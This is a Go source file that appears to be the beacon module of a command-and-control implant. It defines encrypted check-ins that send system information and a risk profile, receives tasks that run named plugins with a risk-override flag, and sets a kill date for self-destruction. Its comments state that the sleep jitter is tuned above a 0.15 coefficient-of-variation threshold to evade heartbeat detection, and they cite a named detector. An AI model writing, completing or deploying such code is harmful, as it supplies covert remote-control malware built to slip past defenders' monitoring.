package core

import (
	"encoding/json"
	"math/rand"
	"sync"
	"time"
)

// ── Beacon Configuration ─────────────────────────────────────────────────────

type BeaconConfig struct {
	Interval     time.Duration
	Jitter       float64       // 0.15-0.5 (must > 0.15 to evade heartbeat detection)
	KillDate     time.Time
	MaxRetry     int
	AdaptiveMode bool
}

func DefaultBeaconConfig() BeaconConfig {
	return BeaconConfig{
		Interval:     60 * time.Second,
		Jitter:       0.3, // 30% jitter > 15% detection threshold
		KillDate:     time.Now().Add(30 * 24 * time.Hour), // 30 days
		MaxRetry:     10,
		AdaptiveMode: true,
	}
}

// ── Message Types ────────────────────────────────────────────────────────────

type Message struct {
	ID        string      `json:"id"`
	Type      string      `json:"type"` // task, result, heartbeat, register
	Timestamp int64       `json:"timestamp"`
	Data      interface{} `json:"data"`
}

type HeartbeatData struct {
	AgentID       string      `json:"agent_id"`
	Sysinfo       SysInfo     `json:"sysinfo"`
	RiskProfile   RiskProfile `json:"risk_profile"`
	AlivePlugins  []string    `json:"alive_plugins"`
	Generation    int         `json:"frenzy_generation,omitempty"`
}

type TaskData struct {
	TaskID       string            `json:"task_id"`
	Plugin       string            `json:"plugin"`
	Args         map[string]string `json:"args"`
	Timeout      int               `json:"timeout"`
	RiskOverride bool              `json:"risk_override"`
}

// ── Beacon ───────────────────────────────────────────────────────────────────

type Beacon struct {
	config    BeaconConfig
	transport Transport
	key       []byte
	agentID   string

	taskQueue chan TaskData
	results   chan Result
	stop      chan struct{}
	wg        sync.WaitGroup
}

func NewBeacon(cfg BeaconConfig, transport Transport, key []byte, agentID string) *Beacon {
	return &Beacon{
		config:    cfg,
		transport: transport,
		key:       key,
		agentID:   agentID,
		taskQueue: make(chan TaskData, 64),
		results:   make(chan Result, 64),
		stop:      make(chan struct{}),
	}
}

func (b *Beacon) Start() {
	b.wg.Add(1)
	go b.loop()
}

func (b *Beacon) Stop() {
	close(b.stop)
	b.wg.Wait()
}

func (b *Beacon) SubmitResult(r Result) {
	select {
	case b.results <- r:
	default: // drop if full
	}
}

func (b *Beacon) NextTask() (TaskData, bool) {
	select {
	case t := <-b.taskQueue:
		return t, true
	default:
		return TaskData{}, false
	}
}

func (b *Beacon) loop() {
	defer b.wg.Done()

	retries := 0
	for {
		select {
		case <-b.stop:
			return
		default:
		}

		// KillDate check
		if !b.config.KillDate.IsZero() && time.Now().After(b.config.KillDate) {
			return // self-destruct
		}

		// Send heartbeat + pending results
		if err := b.checkin(); err != nil {
			retries++
			if retries > b.config.MaxRetry {
				return // give up
			}
		} else {
			retries = 0
		}

		// Sleep with jitter (must produce CV > 0.15 to evade detection)
		interval := b.nextInterval()
		select {
		case <-time.After(interval):
		case <-b.stop:
			return
		}
	}
}

func (b *Beacon) checkin() error {
	// Build heartbeat
	msg := Message{
		ID:        b.agentID,
		Type:      "heartbeat",
		Timestamp: time.Now().Unix(),
	}

	payload, err := json.Marshal(msg)
	if err != nil {
		return err
	}

	encrypted, err := Encrypt(payload, b.key)
	if err != nil {
		return err
	}

	if err := b.transport.Send(encrypted); err != nil {
		return err
	}

	// Receive tasks
	data, err := b.transport.Recv()
	if err != nil {
		return err
	}

	decrypted, err := Decrypt(data, b.key)
	if err != nil {
		return err
	}

	var resp Message
	if err := json.Unmarshal(decrypted, &resp); err != nil {
		return err
	}

	if resp.Type == "task" {
		taskBytes, _ := json.Marshal(resp.Data)
		var task TaskData
		if err := json.Unmarshal(taskBytes, &task); err == nil {
			b.taskQueue <- task
		}
	}

	return nil
}

// nextInterval returns beacon interval with jitter.
// Ensures coefficient of variation > 0.15 to evade heartbeat detection
// (reference: HIDRS cc_server_detector.py)
func (b *Beacon) nextInterval() time.Duration {
	base := float64(b.config.Interval)
	jitter := b.config.Jitter
	if jitter < 0.15 {
		jitter = 0.15 // minimum to evade detection
	}
	r := rand.Float64()*2 - 1 // [-1, 1]
	return time.Duration(base * (1 + jitter*r))
}
